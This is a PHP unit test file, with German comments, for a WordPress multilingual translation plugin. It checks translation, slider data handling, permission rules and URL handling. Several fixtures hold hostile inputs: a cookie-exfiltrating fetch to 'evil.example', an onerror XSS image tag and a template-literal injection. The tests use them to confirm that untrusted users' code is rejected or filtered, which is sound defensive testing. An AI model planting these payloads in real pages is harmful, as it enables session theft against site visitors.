<?php
/*
 * Created on   : Fri Dec 11 2026
 * Author       : Daniel Jörg Schuppelius
 * Author Uri   : https://schuppelius.org
 * Filename     : units.php
 * License      : GNU General Public License v3 or later
 * License Uri  : http://www.gnu.org/licenses/gpl.html
 */
// Tests der Teile, die ohne WordPress laufen: php tests/units.php
// (Rueckgabewert 1, wenn eine Pruefung fehlschlaegt)
if (PHP_SAPI !== "cli") {
    exit(1);
}

define("ABSPATH", __DIR__ . "/");
define("DJS_ML_PLUGIN", "djs-wallstreet-pro-multilingual");
// Nur, was die Dateien beim Laden und in den geprueften Funktionen brauchen
function add_filter(...$args): bool { return true; }
function add_action(...$args): bool { return true; }
function do_action(...$args): void {}
// Der HTML-Filter von WordPress, auf das Noetige verkuerzt: Script-Elemente und Ereignis-Attribute fallen weg.
function wp_kses_post($text) {
    $text = (string) preg_replace('~<script\b[^>]*>.*?</script>~is', "", (string) $text);
    return (string) preg_replace('~\s+on[a-z]+\s*=\s*(?:"[^"]*"|\'[^\']*\'|[^\s>]+)~i', "", $text);
}
// Wie in WordPress (formatting.php)
function wp_pre_kses_less_than($content) {
    return preg_replace_callback('%<[^>]*?((?=<)|>|$)%', static fn($m) => str_contains($m[0], ">") ? $m[0] : esc_html($m[0]), $content);
}
function sanitize_text_field($text): string { return trim(strip_tags((string) $text)); }
function esc_html($text): string { return htmlspecialchars((string) $text, ENT_QUOTES, "UTF-8"); }
function esc_attr($text): string { return htmlspecialchars((string) $text, ENT_QUOTES, "UTF-8"); }
// Rechte des angemeldeten Nutzers: $GLOBALS["caps"]
function current_user_can(string $cap, ...$args): bool { return in_array($cap, $GLOBALS["caps"] ?? [], true); }
// Optionen im Speicher
function get_option(string $name, $default = false) { return $GLOBALS["options"][$name] ?? $default; }
function update_option(string $name, $value, $autoload = null): bool { $GLOBALS["options"][$name] = $value; return true; }

require dirname(__DIR__) . "/includes/languages.php";
require dirname(__DIR__) . "/includes/access.php";
require dirname(__DIR__) . "/includes/translator.php";
require dirname(__DIR__) . "/includes/translations.php";
require dirname(__DIR__) . "/includes/options.php";
require dirname(__DIR__) . "/includes/frame.php";
require dirname(__DIR__) . "/includes/sliders.php";
require dirname(__DIR__) . "/includes/meta.php";
require dirname(__DIR__) . "/includes/catalogs.php";
require dirname(__DIR__) . "/includes/solutions.php";

$count = 0;
$fails = 0;
function check(string $name, $got, $want): void {
    global $count, $fails;
    $count++;
    if ($got !== $want) {
        $fails++;
        echo "FEHLER: $name\n  erwartet: " . var_export($want, true) . "\n  erhalten: " . var_export($got, true) . "\n";
    }
}

// ---------- Uebersetzer: eine Adresse allein ist kein Text ----------

$embed = "<figure class=\"wp-block-embed\"><div class=\"wp-block-embed__wrapper\">\nhttps://example.org/kurzgeschichten/der-spaziergang/\n</div></figure>\n"
    . "<p>www.example.org/seite</p><p>info@example.org</p><p>Mehr unter https://example.org/kontakt/ im Netz.</p><p>Ein Satz.</p>";
check("Kandidaten ohne nackte Adressen", array_keys(DJS_ML_Translator::candidates($embed)), ["Mehr unter https://example.org/kontakt/ im Netz.", "Ein Satz."]);
$dict = ["https://example.org/kurzgeschichten/der-spaziergang/" => "https://en.example.org/short-stories/the-walk/", "Ein Satz." => "A sentence."];
$out = DJS_ML_Translator::translate($embed, $dict);
check("Adresse der Einbettung bleibt", strpos($out, "\nhttps://example.org/kurzgeschichten/der-spaziergang/\n") !== false, true);
check("Text daneben wird uebersetzt", strpos($out, "<p>A sentence.</p>") !== false, true);

// ---------- Slider: Daten der Version 7 ----------

$v7 = [
    "settings" => ["title" => "DJS-Home", "alias" => "djs-home"],
    "slides" => [
        "1" => ["id" => 1, "slide" => ["title" => "Leben", "publish" => ["state" => "published"]], "layers" => [
            "9" => ["alias" => "Titel", "type" => "text", "content" => ["text" => "Das Leben."]],
            "13" => ["type" => "shape", "subtype" => "slidebg"],
        ]],
        "2" => ["id" => 2, "slide" => ["title" => "Entwurf", "publish" => ["state" => "unpublished"]], "layers" => [
            "1" => ["type" => "text", "content" => ["text" => "Noch nicht fertig"]],
        ]],
    ],
];
$seen = [];
$up = static function (string $text, string $kind, string $slide) use (&$seen): string {
    $seen[] = [$kind, $text, $slide];
    return strtoupper($text);
};
$all = djs_ml_slider_walk($v7, $up);
check("v7: Text einer Ebene", $all["slides"]["1"]["layers"]["9"]["content"]["text"], "DAS LEBEN.");
check("v7: Titel der Folie", $all["slides"]["1"]["slide"]["title"], "LEBEN");
check("v7: Ebene ohne Text bleibt", $all["slides"]["1"]["layers"]["13"], ["type" => "shape", "subtype" => "slidebg"]);
check("v7: Name der Ebene bleibt", $all["slides"]["1"]["layers"]["9"]["alias"], "Titel");
check("v7: Einstellungen bleiben", $all["settings"], $v7["settings"]);
check("v7: ohne Auswahl auch unveroeffentlichte Folien", $all["slides"]["2"]["layers"]["1"]["content"]["text"], "NOCH NICHT FERTIG");
$seen = [];
djs_ml_slider_walk($v7, $up, true);
check("v7: nur veroeffentlichte Folien", $seen, [["text", "Leben", "Leben"], ["html", "Das Leben.", "Leben"]]);

// ---------- Slider: Daten der Version 6 ----------

$v6 = [
    "slides" => [
        ["order" => 1, "id" => 5, "params" => ["title" => "Erleben", "state" => "published"], "layers" => [
            ["type" => "text", "text" => "Erlebe", "toggle" => ["text" => "Mehr"]],
        ]],
        ["order" => 2, "id" => 6, "params" => ["title" => "Alt", "state" => "unpublished"], "layers" => [["type" => "text", "text" => "Verborgen"]]],
    ],
    "static_slide" => ["id" => 7, "params" => [], "layers" => [["type" => "button", "text" => "Kontakt"]]],
];
$seen = [];
$out = djs_ml_slider_walk($v6, $up, true);
check("v6: Text, Umschalttext und feste Folie", $seen, [["text", "Erleben", "Erleben"], ["html", "Erlebe", "Erleben"], ["html", "Mehr", "Erleben"], ["html", "Kontakt", ""]]);
check("v6: Text einer Ebene", $out["slides"][0]["layers"][0]["text"], "ERLEBE");
check("v6: feste Folie", $out["static_slide"]["layers"][0]["text"], "KONTAKT");
check("v6: leere Daten", djs_ml_slider_walk([], $up), []);

// ---------- Hinweise zu Texten, die ein Script vergleicht ----------

$hint = static function (string $html, string $text): array {
    return DJS_ML_Translator::check_hints($html, DJS_ML_Translator::candidates($html))[$text] ?? ["hint" => "(kein check)", "related" => []];
};
check("frei: nur als ganze Zeichenkette", $hint('<script>var a="Jahre";if(u==="Jahre"){x=1;}</script><p>Laufzeit in Jahren</p>', "Jahre"), ["hint" => "free", "related" => []]);
check("passend: steht in einem laengeren Text", $hint('<p>Laufzeit in Jahre</p><script>if(w[1]==="Jahre"){x=1;}</script>', "Jahre"), ["hint" => "match", "related" => ["Laufzeit in Jahre"]]);
check("passend: auch in anderer Schreibung", $hint('<script>var b=btn("Zur\\u00fccksetzen");if(s.toLowerCase().indexOf("zur\\u00fccksetzen")>=0){x=1;}</script>', "zurücksetzen"), ["hint" => "match", "related" => ["Zurücksetzen"]]);
check("passend: Leerraum aussen zaehlt nicht", $hint('<script>var s=n+" Jahre";if(u==="Jahre"){x=1;}</script>', "Jahre")["hint"], "free");
check("bleibt: regulaerer Ausdruck", $hint('<script>if(s==="Pfosten"){x=1;}var r=/^(Pfosten|Sparren)/;</script>', "Pfosten"), ["hint" => "keep", "related" => ["code: ){x=1;}var r=/^(Pfosten|Sparren)/;"]]);
check("bleibt: Wert eines Attributs", $hint('<select><option value="Jahre">Jahre</option></select><script>if(v==="Jahre"){x=1;}</script>', "Jahre"), ["hint" => "keep", "related" => ['attribute: value="Jahre"']]);
check("bleibt: technische Stelle", $hint('<script>el.classList.add("aktiv");if(s==="aktiv"){x=1;}</script>', "aktiv")["hint"], "keep");
check("bleibt: Vorlage mit Ausdruck", $hint('<script>var a=`${n} Jahre`;if(u==="Jahre"){x=1;}</script>', "Jahre")["related"], ['template: `${n} Jahre`']);
check("Kommentar zaehlt nicht als Code", $hint("<script>// Jahre zaehlen\nif(u===\"Jahre\"){x=1;}/* Jahre */</script>", "Jahre")["hint"], "free");
check("Kommentare bleiben beim Uebersetzen", DJS_ML_Translator::translate("<script>// Jahre\nif(u===\"Jahre\"){x=1;}</script>", ["Jahre" => "years"]), "<script>// Jahre\nif(u===\"years\"){x=1;}</script>");

// ---------- Sonderersetzungen ohne Treffer ----------

$page = '<p>quo+=","</p><script>if(!komma){quo+=djsNumber.decimal;}var r=/^(Steigung$|Neigung)/;</script><script type="application/json">{"a":"/^krank/"}</script><script>var f=/^urlaub/;</script>';
check("ohne Treffer: nur, was in keinem Script steht", DJS_ML_Translator::unused_code($page, [
    '/^(Steigung$|Neigung)/' => '/^(Rise$|Slope)/',
    '/^urlaub/' => '/^(?:urlaub|vacation)/',
    'quo+=","' => 'quo+="."',
    '/^krank/' => '/^(?:krank|sick)/',
]), ['quo+=","', '/^krank/']);
check("ohne Treffer: keine Ersetzungen", DJS_ML_Translator::unused_code($page, []), []);
check("ohne Treffer: Seite ohne Script", DJS_ML_Translator::unused_code("<p>Text</p>", ["a" => "b"]), ["a"]);

// ---------- Rechte: Sonderersetzungen nur mit unfiltered_html ----------

$have = ["/^(Steigung|Neigung)/" => "/^(Rise|Slope)/"];
$evil = ["/^(Steigung|Neigung)/" => "/^(Rise|Slope)/", "berechne();" => "berechne();fetch('//evil.example/'+document.cookie);"];
check("code: ohne Recht bleibt der alte Stand", djs_ml_code_for_user($evil, $have, false), [$have, true]);
check("code: ohne Recht auch kein Herausnehmen", djs_ml_code_for_user([], $have, false), [$have, true]);
check("code: ohne Recht unveraendert zurueck ist kein Versuch", djs_ml_code_for_user($have + ["x" => ""], $have, false), [$have + ["x" => ""], false]);
check("code: mit Recht wie gewuenscht", djs_ml_code_for_user($evil, $have, true), [$evil, false]);
check("Kommandozeile gilt nur mit DJS_ML_CLI", djs_ml_is_cli(), false);
$GLOBALS["caps"] = ["unfiltered_html"];
check("unfiltered_html heisst vertrauenswuerdig", djs_ml_user_trusted(), true);
$GLOBALS["caps"] = ["manage_options", "edit_theme_options"];
check("Site-Admin ohne unfiltered_html nicht", djs_ml_user_trusted(), false);

// ---------- Rechte: Uebersetzungen ohne unfiltered_html ----------

$xss = '<img src=x onerror=alert(document.domain)>Ergebnis';
check("Script-Zeichenkette: Ereignis-Attribut faellt weg", djs_ml_untrusted_string($xss, ["js"]), "<img src=x>Ergebnis");
check("Kurzcode-Angabe: ebenso", djs_ml_untrusted_string($xss, ["html", "shortcode"]), "<img src=x>Ergebnis");
check("Feld: ebenso", djs_ml_untrusted_string($xss, ["meta"]), "<img src=x>Ergebnis");
check("unbekannte Stelle: ebenso", djs_ml_untrusted_string($xss, []), "<img src=x>Ergebnis");
check("Text und Attribut maskiert der Uebersetzer selbst", djs_ml_untrusted_string($xss, ["html", "attr"]), $xss);
check("ohne < bleibt der Text", djs_ml_untrusted_string("3 > 2 & mehr", ["js"]), "3 > 2 & mehr");
check("< ohne Auszeichnung wird kein Element", djs_ml_untrusted_string("a < b", ["js"]), "a &lt; b");
check("Marken eines Satzes bleiben", djs_ml_untrusted_string("<1>Link</1> danach", ["meta"]), "<1>Link</1> danach");
$candidates = ["Ergebnis" => ["where" => ["js"]], "Hinweis" => ["where" => ["js"]]];
check("nur geaenderte Eintraege werden gefiltert", djs_ml_untrusted_strings(
    ["Ergebnis" => '<b onclick="x()">Result</b>', "Hinweis" => '<i onclick="y()">Note</i>'],
    ["Ergebnis" => '<b onclick="x()">Result</b>'], $candidates
), ["Ergebnis" => '<b onclick="x()">Result</b>', "Hinweis" => "<i>Note</i>"]);

// ---------- Uebersetzer: Zeichenketten im Script ----------

check("js_escape: Backtick und \${", DJS_ML_Translator::js_escape("a`b\${c}", "`"), "a\\`b\\\${c}");
check("js_escape: Script-Ende und Kommentaranfang", DJS_ML_Translator::js_escape("</script><!--", '"'), "<\\/script>\\x3C!--");
check("Vorlage: Uebersetzung beginnt keinen Ausdruck", DJS_ML_Translator::translate("<script>var s=`Jahre`;var t='Jahre';</script>", ["Jahre" => "years \${alert(1)}`+x+`"]),
    "<script>var s=`years \\\${alert(1)}\\`+x+\\``;var t='years \\\${alert(1)}\\`+x+\\`';</script>");

// ---------- Rechte: Texte aus Einstellungen ----------

$GLOBALS["options"][DJS_ML_CUSTOMIZER_FIELDS] = ["wallstreet_pro_options" => ["google_analytics" => ["Global: Analytics", "textarea"], "footer_text" => ["Footer", "text", "edit_theme_options"]]];
check("Felder von vor 0.9.13 verlangen unfiltered_html", djs_ml_customizer_fields()["wallstreet_pro_options"]["google_analytics"][2], "unfiltered_html");
check("Feld mit eigener Berechtigung behaelt sie", djs_ml_customizer_fields()["wallstreet_pro_options"]["footer_text"][2], "edit_theme_options");
$GLOBALS["caps"] = ["manage_options", "edit_theme_options"];
check("Site-Admin: Analytics-Feld nicht", djs_ml_may_edit_field(["Analytics", "textarea", "unfiltered_html"]), false);
check("Site-Admin: Textfeld ja", djs_ml_may_edit_field(["Footer", "text", "edit_theme_options"]), true);
check("ohne Angabe gilt manage_options", djs_ml_may_edit_field(["Toolbox", "text"]), true);
$GLOBALS["options"]["wallstreet_pro_options"] = ["google_analytics" => "gtag('config', 'G-1'); // Statistik", "footer_text" => "Alle Rechte vorbehalten"];
djs_ml_register_option_texts("wallstreet_pro_options", "Theme", static fn() => [
    "google_analytics" => ["Analytics", "textarea", "unfiltered_html"],
    "footer_text" => ["Footer", "text", "edit_theme_options"],
]);
$GLOBALS["options"]["djs_ml_texts_en"] = ["wallstreet_pro_options" => ["google_analytics" => "gtag('config', 'G-1');"]];
djs_ml_save_option_translations("en", ["wallstreet_pro_options" => ["google_analytics" => "fetch('//evil.example/'+document.cookie)", "footer_text" => "All rights reserved"]]);
check("Speichern: Feld ohne Recht bleibt, das andere wird uebernommen", $GLOBALS["options"]["djs_ml_texts_en"],
    ["wallstreet_pro_options" => ["google_analytics" => "gtag('config', 'G-1');", "footer_text" => "All rights reserved"]]);
check("Seite: nur Felder mit Recht", array_keys(djs_ml_option_group_fields(djs_ml_option_texts()[0])), ["footer_text"]);
$GLOBALS["caps"] = ["manage_options", "edit_theme_options", "unfiltered_html"];
check("Super-Admin: alle Felder", array_keys(djs_ml_option_group_fields(djs_ml_option_texts()[0])), ["google_analytics", "footer_text"]);
$GLOBALS["caps"] = [];

// ---------- Sprach-Domain: Port und Schreibung ----------

check("Domain gleich", djs_ml_host_matches("en.example.de", "en.example.de"), true);
check("Standard-Port zaehlt nicht", djs_ml_host_matches("en.example.de:443", "en.example.de"), true);
check("Port 80 ebenso", djs_ml_host_matches("EN.Example.de:80", "en.example.de"), true);
check("anderer Port ist eine andere Adresse", djs_ml_host_matches("en.example.de:8080", "en.example.de"), false);
check("Website mit eigenem Port", djs_ml_host_matches("en.example.de:8080", "en.example.de", 8080), true);
check("eigener Port fehlt", djs_ml_host_matches("en.example.de", "en.example.de", 8080), false);
check("andere Sprache", djs_ml_host_matches("de.example.de", "en.example.de"), false);
check("leere Domain", djs_ml_host_matches("", ""), false);

// ---------- Gemeinsame Domain der Sprachfassungen (Einstellungen des Besuchers) ----------

check("Subdomain: Domain der Website", djs_ml_shared_host("https://example.org", "subdomain", true), "example.org");
check("Subdomain: ohne www", djs_ml_shared_host("https://WWW.Example.org/pfad", "subdomain", true), "example.org");
check("Subdomain: mit Port", djs_ml_shared_host("https://example.org:8443", "subdomain", true), "example.org");
check("Verzeichnis: keine gemeinsame Domain noetig", djs_ml_shared_host("https://example.org", "directory", true), "");
check("ohne weitere Sprache", djs_ml_shared_host("https://example.org", "subdomain", false), "");
check("IP-Adresse", djs_ml_shared_host("http://192.168.1.5", "subdomain", true), "");
check("Name ohne Punkt", djs_ml_shared_host("http://localhost", "subdomain", true), "");
check("ohne Adresse", djs_ml_shared_host("", "subdomain", true), "");

// ---------- hreflang: nur Parameter, die den Inhalt bestimmen ----------

$keep = ["p", "page_id", "s", "paged", "tab"];
check("ohne Parameter", djs_ml_strip_query("https://example.org/toolbox/", $keep), "https://example.org/toolbox/");
check("Kampagne faellt weg", djs_ml_strip_query("https://example.org/toolbox/?utm_source=test", $keep), "https://example.org/toolbox/");
check("Cache-Umgehung faellt weg", djs_ml_strip_query("https://en.example.org/?nc=1", $keep), "https://en.example.org/");
check("Bereich bleibt", djs_ml_strip_query("https://example.org/toolbox/?utm_source=x&tab=mathe&fbclid=1", $keep), "https://example.org/toolbox/?tab=mathe");
check("Reihenfolge und Schreibweise bleiben", djs_ml_strip_query("https://example.org/?s=a%20b&x=1&p=7", $keep), "https://example.org/?s=a%20b&p=7");
check("Anker faellt weg", djs_ml_strip_query("https://example.org/seite/?p=7#kommentare", $keep), "https://example.org/seite/?p=7");
check("Anker ohne Parameter", djs_ml_strip_query("https://example.org/seite/#oben", $keep), "https://example.org/seite/");
check("Feld zaehlt mit seinem Namen", djs_ml_strip_query("https://example.org/?tab%5B%5D=a&laenge[]=5", $keep), "https://example.org/?tab%5B%5D=a");
check("Eingaben eines Tools fallen weg", djs_ml_strip_query("https://example.org/toolbox/leiter/?stufen=8&abstand=28", $keep), "https://example.org/toolbox/leiter/");
check("leere Teile", djs_ml_strip_query("https://example.org/?&&tab=x&", $keep), "https://example.org/?tab=x");
check("nichts zu behalten", djs_ml_strip_query("https://example.org/?tab=x", []), "https://example.org/");

// ---------- Fehler und Loesungen: Felder eines uebernommenen Beitrags ----------

$relabel = static fn(string $before, string $after, array $strings): array => djs_ml_relabelled_string($before, $after, $strings);
check("Beschriftung faellt weg, Marken zaehlen neu", $relabel("<p><strong>Lösung:</strong> Dienst <em>neu</em> starten</p>", "<p>Dienst <em>neu</em> starten</p>",
    ["<1>Lösung:</1> Dienst <2>neu</2> starten" => "<1>Solution:</1> <2>Restart</2> the service"]), ["Dienst <1>neu</1> starten" => "<1>Restart</1> the service"]);
check("Beschriftung ohne weitere Auszeichnung", $relabel("<p><strong>Lösung</strong>: Neu starten.</p>", "<p>Neu starten.</p>", ["<1>Lösung</1>: Neu starten." => "<1>Solution :</1> Restart."]), ["Neu starten." => "Restart."]);
check("Beschriftung als blosser Text", $relabel("<p>Lösung: Neu starten.</p>", "<p>Neu starten.</p>", ["Lösung: Neu starten." => "Fix: Restart."]), ["Neu starten." => "Restart."]);
check("Uebersetzung ohne Beschriftung: kein Eintrag", $relabel("<p>Lösung: Neu starten.</p>", "<p>Neu starten.</p>", ["Lösung: Neu starten." => "Restart."]), []);
check("Nicht uebersetzt: kein Eintrag", $relabel("<p>Lösung: Neu starten.</p>", "<p>Neu starten.</p>", []), []);
check("Anderer Text: kein Eintrag", $relabel("<p>Lösung: Neu starten.</p>", "<p>Etwas anderes.</p>", ["Lösung: Neu starten." => "Fix: Restart."]), []);

// Die Zerlegung selbst liegt im Post-Types-Plugin (dort getestet); hier zaehlt, was daraus im Woerterbuch wird.
final class DJS_Solution_Text {
    public static array $asked = [];
    public static function translated(string $content, callable $translate): array {
        self::$asked = array_map($translate, explode("\n", $content));
        return ["fields" => ["message" => "Access <denied>", "cause" => "", "fix" => "Restart."], "relabelled" => [["<p>Lösung: Neu starten.</p>", "<p>Neu starten.</p>"]]];
    }
}
$strings = ["Meldung: Kein Zugriff" => "Message: Access denied", "Lösung: Neu starten." => "Fix: Restart."];
check("Eintraege fuer Felder und Inhalt", djs_ml_solution_strings("<p>Meldung: Kein Zugriff</p>\n<p>Ursache: offen</p>", ["message" => " Zugriff <verweigert> ", "cause" => "x", "fix" => "Neu starten."], $strings, ["de-DE", "en-US"]),
    ["Zugriff <verweigert>" => "Access <denied>", "Neu starten." => "Restart."]);
check("Nur ganz uebersetzte Absaetze zaehlen", DJS_Solution_Text::$asked, ["<p>Message: Access denied</p>", null]);

// Felder mit reinem Text: "<" beginnt keine Auszeichnung, und der HTML-Filter laesst sie in Ruhe
check("Reiner Text: auch ohne unfiltered_html unveraendert", djs_ml_untrusted_string("Schlüssel von <deb@sury.org> & Co", ["plain"]), "Schlüssel von <deb@sury.org> & Co");
check("Steht er auch im Script, wird gefiltert", djs_ml_untrusted_string("a <script>x()</script>", ["plain", "js"]), "a ");
check("Suchbegriffe sind kein Text des Woerterbuchs", in_array("solution_keywords", djs_ml_solution_meta_keys(), true), false);

// Inhaltstypen mit eigenem Verzeichnis (catalogs.php): die Texte aus ihren Einstellungen
function djs_guide_settings_fields(): array {
    return [
        "overview" => ["title" => "Overview", "fields" => ["guide_archive_title" => ["text", "Title", ""], "guide_archive_intro" => ["textarea", "Introduction", ""]]],
        "entry" => ["title" => "Single guide", "fields" => ["guide_default_view" => ["select", "View", "", []], "guide_help_title" => ["text", "Box", ""], "guide_comments" => ["checkbox", "Comments", ""]]],
    ];
}
check("Einstellungen: nur Textfelder, mit ihrem Abschnitt davor", djs_ml_catalog_setting_texts("guides"), [
    "guide_archive_title" => ["Overview: Title", "text"], "guide_archive_intro" => ["Overview: Introduction", "textarea"], "guide_help_title" => ["Single guide: Box", "text"],
]);
check("Einstellungen: ohne das Post-Types-Plugin keine", djs_ml_catalog_setting_texts("solutions"), []);
check("Verzeichnisse: Typ und Anfang der Feldnamen", array_map(static fn(array $catalog): array => [$catalog["type"], $catalog["prefix"]], djs_ml_catalogs()),
    ["solutions" => ["wallstreet_solution", "solution"], "guides" => ["wallstreet_guide", "guide"], "media" => ["wallstreet_media", "media"]]);

echo "$count Pruefungen, $fails Fehler\n";
exit($fails ? 1 : 0);
